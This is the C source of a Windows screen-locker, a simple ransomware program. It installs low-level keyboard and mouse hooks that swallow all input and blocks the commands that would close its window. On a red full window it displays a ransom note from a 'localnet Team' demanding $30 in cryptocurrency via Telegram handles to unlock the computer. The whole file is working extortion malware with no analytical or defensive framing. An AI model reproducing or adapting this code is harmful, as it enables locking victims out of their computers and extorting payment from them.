#include <Windows.h>

HHOOK hKeyboardHook;
HHOOK hMouseHook;

LRESULT CALLBACK Keyboard(int nCode, WPARAM wParam, LPARAM lParam) {
    return 1;
}

LRESULT CALLBACK Mouse(int nCode, WPARAM wParam, LPARAM lParam) {
    return 1;
}

void Start() {
    hKeyboardHook = SetWindowsHookEx(WH_KEYBOARD_LL, Keyboard, NULL, 0);
    hMouseHook = SetWindowsHookEx(WH_MOUSE_LL, Mouse, NULL, 0);
}

LRESULT CALLBACK WindowsProc(
    HWND hwnd,
    UINT msg,
    WPARAM wparam,
    LPARAM lparam)
{
    switch (msg)
    {

    case WM_CLOSE:
        return 0;

    case WM_SYSCOMMAND:
        return 0;

    case WM_PAINT:
    {
        PAINTSTRUCT win;
        HDC hdc = BeginPaint(hwnd, &win);
        SetTextColor(hdc, RGB(255, 255, 255));
        SetBkColor(hdc, RGB(255, 0, 0));

        TextOut(hdc, 400, 10, L"WARNING!", 8);
        TextOut(hdc, 290, 35, L"The localnet team has blocked your computer", 43);
        TextOut(hdc, 350, 55, L"Tell your computer for now.", 27);
        TextOut(hdc, 250, 350, L"               HOW DO I UNLOCK MY COMPUTER ?  ", 48);
        SetTextColor(hdc, RGB(255, 255, 255));
        TextOut(hdc, 280, 400, L"Write to @bootlocal or @Quantum_elite (telegram)", 50);
        TextOut(hdc, 320, 420, L"pay $30 to a cryptocurrency wallet", 35);
        TextOut(hdc, 330, 440, L"Go to get instruction for unlock.", 35);
        TextOut(hdc, 385, 500, L"localnet Team.", 15);

        TextOut(hdc, 340, 90, L"    ⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄", 24);
        TextOut(hdc, 340, 110, L"⠄⠄⠄⠄⠄⠄⠄⠄⠄⣀⡀⠄⠄⢀⣀⠄⠄⠄⠄⠄⠄⠄⠄⠄", 25);
        TextOut(hdc, 340, 130, L"⠄⠄⠄⠄⣠⣄⠄⠄⠈⣿⡇⠄⠄⢸⣿⠁⠄⠄⣠⣄⠄⠄⠄⠄", 25);
        TextOut(hdc, 340, 150, L"⠄⠄⠄⠄⠙⣿⣆⠄⠄⢻⣿⠄⠄⣿⡟⠄⠄⣰⣿⠋⠄⠄⠄⠄", 25);
        TextOut(hdc, 340, 170, L"⠻⣷⣄⠄⠄⠙⠟⠄⢀⣀⣁⣠⣄⣈⣀⡀⠄⠻⠋⠄⠄⣠⣾⠟", 25);
        TextOut(hdc, 340, 190, L"⠄⠈⠻⠷⠄⣠⣴⠾⠟⠛⢻⣿⣿⣿⣿⡿⠷⣦⣄⠄⠾⠟⠁⠄", 25);
        TextOut(hdc, 340, 210, L"⠄⠄⢀⣴⡾⠛⠁⠄⣤⣤⣾⣿⣿⣿⣿⣿⠄⠈⠛⢷⣦⡀⠄⠄", 25);
        TextOut(hdc, 340, 230, L"⠄⠄⢾⣯⡀⠄⠄⠄⠻⣿⣿⣿⣿⣿⣿⠟⠄⠄⠄⢀⣽⡷⠄⠄", 25);
        TextOut(hdc, 340, 250, L"⠄⠄⠄⠙⢿⣦⡀⠄⠄⠈⠻⠿⠿⠟⠁⠄⠄⢀⣴⡿⠋⠄⠄⠄", 25);
        TextOut(hdc, 340, 270, L"⠄⠄⠄⠄⠄⠈⠛⠷⣶⣤⣤⣀⣀⣤⣤⣶⠾⠛⠁⠄⠄⠄⠄⠄", 25);
        TextOut(hdc, 340, 290, L"⠄⠄⠄⠄⠄⠄⠄⠄⠄⠉⠉⠉⠉⠉⠉⠄⠄⠄⠄⠄⠄⠄⠄⠄", 25);
        TextOut(hdc, 340, 310, L"    ⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄⠄", 24);

        EndPaint(hwnd, &win);
        return 0;
    }

    default:
        return DefWindowProc(hwnd, msg, wparam, lparam);
    }
}

int WINAPI WinMain(
    HINSTANCE hinst,
    HINSTANCE hinstX,
    LPSTR lpcmd,
    int cmdshow)
{
    WNDCLASS wc = { 0 };
    wc.lpfnWndProc = WindowsProc;
    wc.hInstance = hinst;
    wc.lpszClassName = L"Class";
    wc.hCursor = LoadCursor(NULL, IDC_ARROW);
    wc.hbrBackground = CreateSolidBrush(RGB(255, 0, 0));

    RegisterClass(&wc);

    HWND hwnd = CreateWindow(
        L"Class",
        L"NuanceProcess",
        WS_OVERLAPPEDWINDOW,
        500, 400,
        940, 600,
        NULL, NULL,
        hinst, NULL
    );

    ShowWindow(hwnd, cmdshow);
    UpdateWindow(hwnd);

    Start();

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0))
    {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    return (int)msg.wParam;
}